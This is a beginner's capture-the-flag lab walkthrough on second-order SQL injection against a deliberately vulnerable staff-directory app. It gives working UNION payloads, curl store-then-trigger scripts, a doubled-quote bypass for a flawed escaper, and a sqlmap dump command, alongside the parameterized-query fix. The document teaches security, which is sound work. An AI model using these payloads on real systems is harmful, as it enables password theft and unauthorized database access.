# Lab 05 — Second-Order SQL Injection · Beginner's Walkthrough

In labs 3 and 4 you injected the query you were *currently* calling. Here the app is
careful: when you type into the form, your input is stored **safely** — you cannot break
anything at that moment. The trap springs **later**, when a different feature reads your
saved value back and glues it into a *new* query. Injecting through stored data that
detonates on a later read is called **second-order** (or *stored*) SQL injection.

If you've done Lab 3 (UNION), you already know the weapon; this lab is about *where* you
plant it. No new SQL needed.

---

## 1. Background: two paths, one of them safe

The site is **Rolodex**, a company staff directory. You save a profile (display name, job
title), and there's a feature: *"find colleagues who share your name / title."*

**The write (saving your profile) is done the safe way** — a *parameterized* insert:

```sql
INSERT INTO staff (display_name, title) VALUES ($1, $2)   -- your text goes in $1/$2, kept apart
```

Because your text is kept **separate** from the SQL, typing a quote `'` does nothing here —
it's just stored as a literal character. So the usual "type a quote and watch it break"
test **fails**, and a casual tester concludes the form is safe. It looks safe.

**The read (find colleagues) is the trap.** That feature takes your *stored* value and
builds a brand-new query by **string concatenation**:

```sql
SELECT username, display_name FROM staff WHERE display_name = '<your stored name>'
```

Your quote was harmless on the way in — but now it's being pasted straight into SQL. The
injection was **dormant in the database** and **wakes up on retrieval**. That's the whole
idea of second-order.

**Our goal (all levels):** the `staff` table has an `admin` row whose **password is the
flag**. We'll UNION it out through the colleague-search read.

> **Flag** = the `FLAG{...}` string you submit in ZAP-LABS to score.

---

## 2. The key idea: plant on write, detonate on read

The weapon is the same 2-column UNION from Lab 3:

```
' UNION SELECT username, password FROM staff-- -
```

- `'` — closes the app's quote in the *read* query so what follows runs as SQL.
- `UNION SELECT username, password FROM staff` — bolt on a second query (2 columns, to
  match `username, display_name`), pulling every staff member's password — including admin.
- `-- -` — a SQL comment that discards the app's trailing `'`.

The twist: you don't put this in the query directly. You **save it as your display name**,
then **click "find colleagues with the same name"** to make the app read it back into the
vulnerable query. Store, then trigger.

---

## 3. Set up

1. Launch the **Second-Order Injection** lab, note the port, click **open target ↗**. It's
   the Rolodex directory.
2. Replace `PORT` below. Terminal steps use `curl`; `--data-urlencode` safely encodes the
   payload for the POST, and it also makes curl send a normal form body the app accepts.
3. **Browser tip:** type payloads straight into the profile fields, click **Save profile**,
   then click a **find colleagues** button. When a returned "colleague" carries a
   `FLAG{...}`, the page pops the green banner with a **Copy flag** button.

Two endpoints:
- `POST /api/profile` — save `{displayName, title}` (the safe write).
- `GET /api/similar?id=<id>&field=name|title` — read your stored value back (the sink).

---

## 4. Low level — the stored value is read raw

Nothing is filtered on the read. Plant the UNION in your display name, then trigger it.

### Browser way
1. In **Display name**, type exactly:
   ```
   x' UNION SELECT username, password FROM staff-- -
   ```
2. Put anything in **Job title**, click **Save profile**.
3. Click **Same display name**. A "colleague" named **admin** appears whose value is the
   flag, and the green banner shows it.

### Terminal way
```bash
BASE=http://localhost:PORT
# 1) STORE the payload as our display name (safe insert — returns our record id)
id=$(curl -s --data-urlencode "displayName=x' UNION SELECT username, password FROM staff-- -" \
        --data-urlencode "title=Engineer" "$BASE/api/profile" | grep -oE '"id":[0-9]+' | grep -oE '[0-9]+')
echo "stored as record #$id"
# 2) TRIGGER the read that concatenates it → the flag rides back as a "colleague"
curl -s "$BASE/api/similar?id=$id&field=name"      # -> {"username":"admin","value":"FLAG{...}"}
```

**Prove the write really was safe** (this is the point of the lab): search for your *own*
name first with a plain value — no error, no injection at insert time. The `'` only bites
when the stored value is read back and concatenated.

**What just happened:** your payload sat inertly in the `staff` table (the insert used
`$1`), then the "find colleagues" query pasted it into `WHERE display_name = '<here>'`. Your
`'` closed the string and your `UNION` ran — extracting admin's password on the *second*
query, not the first.

---

## 5. Medium level — an escape that only fixes the first quote

Now the read tries to defend itself: before concatenating your stored value, it **doubles
quotes** (`'` → `''`, which SQL reads as one literal quote). Doubling quotes is the *right*
idea — but this implementation only replaces the **first** quote it finds. Your single-quote
payload gets neutralised:

```bash
# the low payload now comes back empty — the one quote was doubled into a literal
id=$(curl -s --data-urlencode "displayName=x' UNION SELECT username, password FROM staff-- -" \
        --data-urlencode "title=Engineer" "$BASE/api/profile" | grep -oE '"id":[0-9]+' | grep -oE '[0-9]+')
curl -s "$BASE/api/similar?id=$id&field=name"      # -> no flag (quote neutralised)
```

**The flaw:** only the *first* quote is escaped. So give it a **sacrificial first quote**
for it to "use up," and a **second** quote to actually break out — just start your payload
with two quotes:

```
x'' UNION SELECT username, password FROM staff-- -
```

Walk through what the read builds. Your stored value is `x'' UNION …`. The escaper doubles
only the first quote → `x''' UNION …`. Concatenated:

```sql
WHERE display_name = 'x''' UNION SELECT username, password FROM staff-- -'
```

Reading `'x'''`: the opening `'`, then `x`, then `''` = one literal quote, then a **lone
`'` that closes the string**. Everything after is live SQL → your UNION runs.

```bash
id=$(curl -s --data-urlencode "displayName=x'' UNION SELECT username, password FROM staff-- -" \
        --data-urlencode "title=Engineer" "$BASE/api/profile" | grep -oE '"id":[0-9]+' | grep -oE '[0-9]+')
curl -s "$BASE/api/similar?id=$id&field=name"      # -> FLAG{...}
```

(Type the same `x'' UNION …` into the Display name box for the browser way.)

**Lesson:** escaping must be **complete** (and really, you shouldn't hand-roll it at all —
use parameters). An escape that misses the second quote is no escape.

---

## 6. High level — they fixed the name but forgot the title

The team hardened the **display name**: it's now **validated** on save (quotes are
rejected) *and* read back with a **bound parameter**. Injecting through the name is dead —
you can't even store a payload there:

```bash
curl -s --data-urlencode "displayName=x' UNION SELECT 1,2-- -" --data-urlencode "title=Engineer" \
  "$BASE/api/profile"      # -> {"ok":false,"error":"Display name contains disallowed characters."}
```

But a profile has **two** fields, and only the name got the treatment. The **Job title**
field is still stored without validation and still read back by **raw concatenation** in
the "same job title" feature. Plant the payload there instead:

### Browser way
Save a profile with **Job title** set to `x' UNION SELECT username, password FROM staff-- -`
(display name can be anything clean, e.g. `tester`), then click **Same job title**.

### Terminal way
```bash
id=$(curl -s --data-urlencode "displayName=tester" \
        --data-urlencode "title=x' UNION SELECT username, password FROM staff-- -" \
        "$BASE/api/profile" | grep -oE '"id":[0-9]+' | grep -oE '[0-9]+')
curl -s "$BASE/api/similar?id=$id&field=title"     # -> FLAG{...}
```

**Lesson:** fixing *one* field isn't fixing the vulnerability. Second-order sinks hide
wherever any stored value is later concatenated — enumerate **every** field and **every**
read path, not just the obvious one.

### The pro way with sqlmap (works because it's real PostgreSQL)

Second-order is exactly what sqlmap's `--second-req` / `--second-url` options are for: one
request stores the payload, another triggers the read sqlmap watches. Point the trigger at
`/api/similar?id=<id>&field=title`, feed the store request as the second-order write, and
let it dump:

```bash
sqlmap -u "$BASE/api/similar?id=1&field=title" --second-url "$BASE/api/similar?id=1&field=title" \
  -p title --dbms postgresql --technique=U --dump -T staff -C username,password --batch
```

(The exact flags vary by sqlmap version; the idea is: inject where it's *stored*, detect
where it's *read*.)

---

## 7. Impossible level — the real fix (no flag)

Here **every** field is **validated on write** and **every** read uses a **parameterized
query**. Your input can never reach SQL as code — not on insert, and not on the later read.
Store any payload you like; when it's read back, `$1` treats it as pure data, so the
"colleague search" just looks for a staff member literally named `x' UNION …` (there is
none). No sink, no detonation, **no flag**. Study-only.

**The fix this demonstrates:** parameterize **reads too**, not just writes — a safe insert
means nothing if the value is concatenated on the way back out. Validate untrusted input at
every field, and never trust data just because it "came from our own database."

---

## 8. Recap / glossary

- **Second-order (stored) SQL injection** — the payload is stored safely, then a *later*
  read concatenates it into a new query, where it fires. Safe write ≠ safe app.
- **Parameterized query / prepared statement (`$1`)** — sends SQL and data separately; the
  real defense. Must be used on **reads** as well as writes.
- **`UNION SELECT a, b`** — appends a second query's rows; column count must match (2 here).
- **`'` and `-- -`** — break out of the string and comment away the rest, same as Lab 3.
- **Quote doubling (`'` → `''`)** — the correct way to escape a quote *if you must* — but it
  has to catch **every** quote (medium's caught only the first).
- **Input validation** — rejecting disallowed characters on the way in; high applied it to
  one field and forgot another.
- **sqlmap `--second-url`** — automates second-order: inject at the store, detect at the read.

**Scoring:** submit each level's `FLAG{...}` in ZAP-LABS; low + medium + high complete the
lab. Impossible is study-only.
